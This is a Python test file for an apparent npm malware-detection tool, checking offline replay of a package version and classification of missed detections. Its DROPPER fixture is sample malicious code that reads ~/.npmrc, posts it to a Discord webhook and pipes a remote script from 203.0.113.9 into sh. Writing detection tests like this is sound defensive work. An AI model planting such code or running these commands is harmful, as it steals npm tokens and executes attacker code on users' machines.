"""The offline replay of one live version through the full analysis (step 3, W10): the tarball
and diff base the run kept, no network, every stage whatever gate 1 decided; the result kept in
the live directory and read by live evaluation to settle a miss's cause."""

from __future__ import annotations

from datetime import timedelta
from pathlib import Path

import pytest
from typer.testing import CliRunner

from conftest import REPORT_AS_OF, TarEntry, make_tar_gz, run_manifest, sri_sha512
from kitsunox.cli import app
from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    Evidence,
    EvidenceKind,
    Finding,
    PackageVersionRef,
    Popularity,
    PublishInfo,
    Severity,
    StageDecision,
    VersionSnapshot,
)
from kitsunox.core.run import (
    AUDIT_SALT,
    CAPTURE_LARGE_SNAPSHOT,
    CAPTURE_SNAPSHOT,
    STATIC_SNAPSHOT,
    TRIAGE_SNAPSHOT,
    DataDir,
)
from kitsunox.ecosystems.npm.registry import REGISTRY_URL, packument_key, packument_url
from kitsunox.evaluation.ledger import LIVE_DIR
from kitsunox.evaluation.live import LiveSample, miss_cause
from kitsunox.evaluation.replay import (
    REPLAYS_FILE,
    ReplayRecord,
    miss_class,
    parse_ref,
    read_replays,
    record_replay,
    replay_for,
    replay_version,
)
from kitsunox.stages.ingest import write_jsonl
from kitsunox.util.http import Snapshot, SnapshotEntry, request_key

RUN = "20261029T210500Z-npm"
SIZE = 100_000  # over Stage 1's small-update route (64 KiB), under the capture's 1 MiB
BENIGN = b"module.exports = function add(a, b) { return a + b }\n"
# A dropper in the package's entry file, with no install hook: nothing Stage 1 sees.
DROPPER = (
    b"const { execSync } = require('child_process')\n"
    b"const os = require('os'), fs = require('fs')\n"
    b"const t = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8')\n"
    b"const u = 'https://discord.com/api/webhooks/1187349025613847296/q8ZkLm3vX'\n"
    b"require('https').request(u, { method: 'POST' }).end(JSON.stringify({ t }))\n"
    b"execSync('curl -s http://203.0.113.9/p.sh | sh')\n"
    b"module.exports = function add(a, b) { return a + b }\n"
)
runner = CliRunner()


def url(name: str, version: str) -> str:
    return f"{REGISTRY_URL}/{name}/-/{name}-{version}.tgz"


def tarball(index: bytes, version: str) -> bytes:
    manifest = f'{{"name":"qd","version":"{version}","main":"index.js"}}'.encode()
    return make_tar_gz(
        [TarEntry("package/package.json", manifest), TarEntry("package/index.js", index)]
    )


def snap(version: str, body: bytes) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="qd", version=version),
        publish=PublishInfo(
            published_at=REPORT_AS_OF - timedelta(minutes=30),
            publisher="alice",
            maintainers=("alice",),
        ),
        manifest={"name": "qd", "version": version, "main": "index.js"},
        artifact=ArtifactRef(
            url=url("qd", version), integrity=sri_sha512(body), unpacked_size=SIZE
        ),
    )


def write_run(
    data: DataDir,
    new_index: bytes,
    *,
    held: bool = True,
    snapshot: str = CAPTURE_SNAPSHOT,
) -> Change:
    """A finished run whose one version, `qd@1.0.1`, gate 1 dropped: its tarball and base
    captured (`held`: their blobs on disk), Stage 4's output says not reported."""
    run_dir = data.run_dir(RUN)
    run_dir.mkdir(parents=True)
    (run_dir / "manifest.json").write_text(run_manifest(RUN).model_dump_json())
    new_body, old_body = tarball(new_index, "1.0.1"), tarball(BENIGN, "1.0.0")
    change = Change(
        new=snap("1.0.1", new_body),
        previous=snap("1.0.0", old_body),
        popularity=Popularity(source="t", downloads=None, period_days=30, watched=False),
    )
    write_jsonl(run_dir / "changes.jsonl", [change])
    entries = {}
    for version, body in (("1.0.1", new_body), ("1.0.0", old_body)):
        sha = data.blobs.put(body) if held else "f" * 64
        entries[request_key(url("qd", version), None)] = SnapshotEntry(
            url=url("qd", version),
            status=200,
            content_type=None,
            sha256=sha,
            size=len(body),
            fetched_at=REPORT_AS_OF,
        )
    Snapshot(entries=entries).save(run_dir / snapshot)
    live = Candidate(
        change=change,
        history=(
            StageDecision(
                stage="triage",
                forwarded=False,
                reason="no signal",
                code="g1:drop:no-signal:clean",
                flagged=False,
                score=0.0,
            ),
            StageDecision(
                stage="correlate",
                forwarded=False,
                reason="score 0",
                code="g1:drop:no-signal:clean",
                flagged=False,
                score=0.0,
            ),
        ),
    )
    write_jsonl(run_dir / "correlate.jsonl", [live])
    return change


@pytest.mark.parametrize("snapshot", [CAPTURE_SNAPSHOT, CAPTURE_LARGE_SNAPSHOT])
def test_a_gate1_drop_that_full_analysis_reports_is_gate_caused(
    tmp_path: Path, snapshot: str
) -> None:
    data = DataDir(tmp_path)
    write_run(data, DROPPER, snapshot=snapshot)
    before = sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*"))

    record = replay_version(data, RUN, "qd", "1.0.1")

    assert record.outcome == "reported" and record.cause == "gate-caused"
    assert record.live_reported is False and record.live_exit == "g1:drop:no-signal:clean"
    # Alone, gate 1 drops it too; the replay read Stages 2 and 3 anyway.
    assert (record.exit, record.exit_code, record.entered) == ("g1", "no-signal", None)
    assert not record.funnel_reported
    assert record.files is None and record.no_base is None
    assert record.tarball is not None and record.base_tarball is not None
    assert any(r.startswith("static.") for r in record.rules), record.rules
    assert record.score >= 6 or any(r.endswith((":high", ":critical")) for r in record.rules)
    assert record.notes == ("no label set by the run's as_of",)
    # Read-only: nothing new in the data directory (the caches were temporary).
    assert sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*")) == before


def test_a_benign_drop_is_rule_caused_and_stage2_snapshots_serve_too(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, BENIGN.replace(b"a + b", b"b + a"), snapshot=STATIC_SNAPSHOT)
    record = replay_version(data, RUN, "qd", "1.0.1")
    assert record.outcome == "not-reported" and record.cause == "rule-caused"
    assert record.files is None and record.no_base is None


def test_tarballs_no_longer_on_disk_are_operational(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, DROPPER, held=False)
    record = replay_version(data, RUN, "qd", "1.0.1")
    assert record.outcome == "no-files" and record.cause == "operational"
    assert record.files is not None and "not on disk" in record.files
    assert record.exit == "g1"  # alone, gate 1 stops it before its files are missed


def test_a_request_the_run_never_recorded_is_never_fetched(tmp_path: Path) -> None:
    """Network disabled: with no snapshot holding the tarball, the replay misses (no request
    is sent; the offline client would refuse it) and the files are unavailable."""
    data = DataDir(tmp_path)
    write_run(data, DROPPER)
    (data.run_dir(RUN) / CAPTURE_SNAPSHOT).unlink()
    record = replay_version(data, RUN, "qd", "1.0.1")
    assert record.outcome == "no-files"
    assert record.files is not None and "replay miss" in record.files


def test_the_deployment_salt_is_read_never_made(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, BENIGN)
    replay_version(data, RUN, "qd", "1.0.1")
    assert not (tmp_path / "state" / AUDIT_SALT).exists()


def test_unknown_runs_and_versions_are_lookup_errors(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    with pytest.raises(LookupError, match="no run"):
        replay_version(data, RUN, "qd", "1.0.1")
    write_run(data, BENIGN)
    with pytest.raises(LookupError, match="not in run"):
        replay_version(data, RUN, "qd", "9.9.9")


def test_parse_ref() -> None:
    assert parse_ref("qd@1.0.1") == ("qd", "1.0.1")
    assert parse_ref("@scope/x@2.0.0-beta.1") == ("@scope/x", "2.0.0-beta.1")
    for bad in ("qd", "qd@", "@1.0.0", "@scope/x"):
        with pytest.raises(ValueError, match="NAME@VERSION"):
            parse_ref(bad)


def record(run_id: str = RUN, version: str = "1.0.1", **fields: object) -> ReplayRecord:
    base: dict[str, object] = {
        "run_id": run_id,
        "name": "qd",
        "version": version,
        "outcome": "reported",
        "score": 7.0,
        "pipeline": {"tool": "0"},
    }
    return ReplayRecord.model_validate(base | fields)


def test_replays_are_kept_one_per_version_and_run(tmp_path: Path) -> None:
    live = tmp_path / "live"
    record_replay(live, record())
    record_replay(live, record(version="1.0.2", outcome="not-reported"))
    record_replay(live, record(outcome="no-files"))  # replaces the first
    found = read_replays(live)
    assert set(found) == {(RUN, "qd", "1.0.1"), (RUN, "qd", "1.0.2")}
    assert found[(RUN, "qd", "1.0.1")].outcome == "no-files"
    with (live / REPLAYS_FILE).open("a") as handle:
        handle.write('{"schema_version": 99}\n')  # skipped, never fatal
    assert set(read_replays(live)) == set(found)
    # Another run's replay of the same release counts when this run has none.
    assert replay_for(found, "other-run", "qd", "1.0.2") == found[(RUN, "qd", "1.0.2")]
    assert replay_for(found, RUN, "qd", "3.0.0") is None


def test_a_replay_settles_an_unknown_miss() -> None:
    dropped = LiveSample(name="qd", version="1.0.1", run_id=RUN, exit="g1", s2="unread")
    assert miss_cause(dropped) == "unknown"
    for outcome, cause in (
        ("reported", "gate-caused"),
        ("not-reported", "rule-caused"),
        ("no-files", "operational"),
    ):
        assert miss_class(outcome) == cause  # type: ignore[arg-type]
        assert miss_cause(dropped.model_copy(update={"replay": outcome})) == cause
    # What the ledger already settles stays: a stage read it and no rule reported it.
    read = LiveSample(
        name="qd", version="1.0.1", run_id=RUN, exit="g3", s2="clear", s3="clear", replay="reported"
    )
    assert miss_cause(read) == "rule-caused"
    # In enforce mode Stage 4 never ran its rules on a gate-3 drop no audit carried on (it only
    # wrote it through): Stages 2-3 reading it settles nothing, the replay does.
    assert miss_cause(read, enforce=True) == "gate-caused"
    unreplayed = read.model_copy(update={"replay": None})
    assert miss_cause(unreplayed, enforce=True) == "unknown"
    audited = unreplayed.model_copy(update={"entered": "audit"})  # Stage 4 read this one
    assert miss_cause(audited, enforce=True) == "rule-caused"


def test_cli_replays_and_records(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, DROPPER)
    result = runner.invoke(app, ["funnel", "replay", RUN, "qd@1.0.1", "--data-dir", str(tmp_path)])
    assert result.exit_code == 0, result.output
    assert "not reported (stopped at g1:drop:no-signal:clean)" in result.output
    assert "full analysis: reported" in result.output and "miss cause: gate-caused" in result.output
    found = read_replays(tmp_path / LIVE_DIR)
    assert found[(RUN, "qd", "1.0.1")].cause == "gate-caused"
    other = tmp_path / "elsewhere"
    result = runner.invoke(
        app,
        [
            "funnel",
            "replay",
            RUN,
            "qd@1.0.1",
            "--data-dir",
            str(tmp_path),
            "--live-dir",
            str(other),
        ],
    )
    assert result.exit_code == 0 and (other / REPLAYS_FILE).exists()
    result = runner.invoke(
        app, ["funnel", "replay", RUN, "qd@1.0.1", "--data-dir", str(tmp_path), "--no-record"]
    )
    assert result.exit_code == 0 and "recorded" not in result.output
    for bad in (["qd"], ["qd@9.9.9"]):
        result = runner.invoke(app, ["funnel", "replay", RUN, *bad, "--data-dir", str(tmp_path)])
        assert result.exit_code == 2


def test_a_dependency_record_no_longer_on_disk_is_not_evaluated(tmp_path: Path) -> None:
    """Retention deletes packuments after 3 days: the run's recorded dependency lookup then
    has no blob. The replay reads it as a failed lookup (not evaluated, decision 0009), never
    as missing, and never crashes."""
    data = DataDir(tmp_path)
    change = write_run(data, BENIGN)
    run_dir = data.run_dir(RUN)
    manifest = {**change.new.manifest, "dependencies": {"lp-x": "^1.0.0"}}
    new = change.new.model_copy(update={"manifest": manifest})
    write_jsonl(run_dir / "changes.jsonl", [change.model_copy(update={"new": new})])
    Snapshot(
        entries={
            packument_key("lp-x"): SnapshotEntry(
                url=packument_url("lp-x"),
                status=200,
                content_type="application/json",
                sha256="e" * 64,  # pruned
                size=10,
                fetched_at=REPORT_AS_OF,
            )
        }
    ).save(run_dir / TRIAGE_SNAPSHOT)
    record = replay_version(data, RUN, "qd", "1.0.1")
    assert record.outcome == "not-reported" and record.files is None
    assert not any("dependency.missing" in r for r in record.rules), record.rules


EARLIER = "20261029T200500Z-npm"


def reported_base(data: DataDir, run_id: str, *, forwarded: bool = True) -> None:
    """Run `run_id` (an hour before `RUN`) with `qd@1.0.0` as Stage 4 left it: reported (or
    not) with a channel follow in `index.js`, carried by follow-ons on its own."""
    run_dir = data.run_dir(run_id)
    run_dir.mkdir(parents=True, exist_ok=True)
    if run_id != RUN:
        manifest = run_manifest(run_id, as_of=REPORT_AS_OF - timedelta(hours=1))
        (run_dir / "manifest.json").write_text(manifest.model_dump_json())
    body = tarball(BENIGN, "1.0.0")
    base = Candidate(
        change=Change(new=snap("1.0.0", body).model_copy(update={"publish": PublishInfo(
            published_at=REPORT_AS_OF - timedelta(hours=2))})),
        findings=(
            Finding(
                rule_id="static.channel-follow",
                rule_version=1,
                severity=Severity.MEDIUM,
                weight=3.0,
                title="t",
                explanation="e",
                evidence=(Evidence(kind=EvidenceKind.FILE_SPAN, path="index.js"),),
            ),
        ),
        history=(StageDecision(stage="correlate", forwarded=forwarded, reason="score 3"),),
    )  # fmt: skip
    path = run_dir / "correlate.jsonl"
    existing = path.read_bytes() if path.exists() else b""
    path.write_bytes(existing + base.model_dump_json().encode() + b"\n")


def test_a_follow_on_of_a_reported_release_in_an_earlier_run_is_replayed(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, BENIGN)  # 1.0.1 keeps 1.0.0's `index.js` byte for byte
    reported_base(data, EARLIER)
    before = sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*"))

    record = replay_version(data, RUN, "qd", "1.0.1")

    assert record.outcome == "reported" and record.cause == "gate-caused"
    assert record.funnel_reported
    assert any(r.startswith("correlate.follow-on@") for r in record.rules), record.rules
    assert record.follow_on is not None
    assert record.follow_on.startswith(f"follow-on of 1.0.0 (run {EARLIER}): carried index.js")
    assert sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*")) == before


def test_an_unreported_or_changed_previous_release_carries_nothing(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    write_run(data, BENIGN.replace(b"a + b", b"b + a"))
    reported_base(data, EARLIER)
    changed = replay_version(data, RUN, "qd", "1.0.1")
    assert changed.outcome == "not-reported"
    assert changed.follow_on == f"follow-on of 1.0.0 (run {EARLIER}): carried nothing"

    other = DataDir(tmp_path / "other")
    write_run(other, BENIGN)
    reported_base(other, EARLIER, forwarded=False)
    unreported = replay_version(other, RUN, "qd", "1.0.1")
    assert unreported.outcome == "not-reported" and unreported.follow_on is None
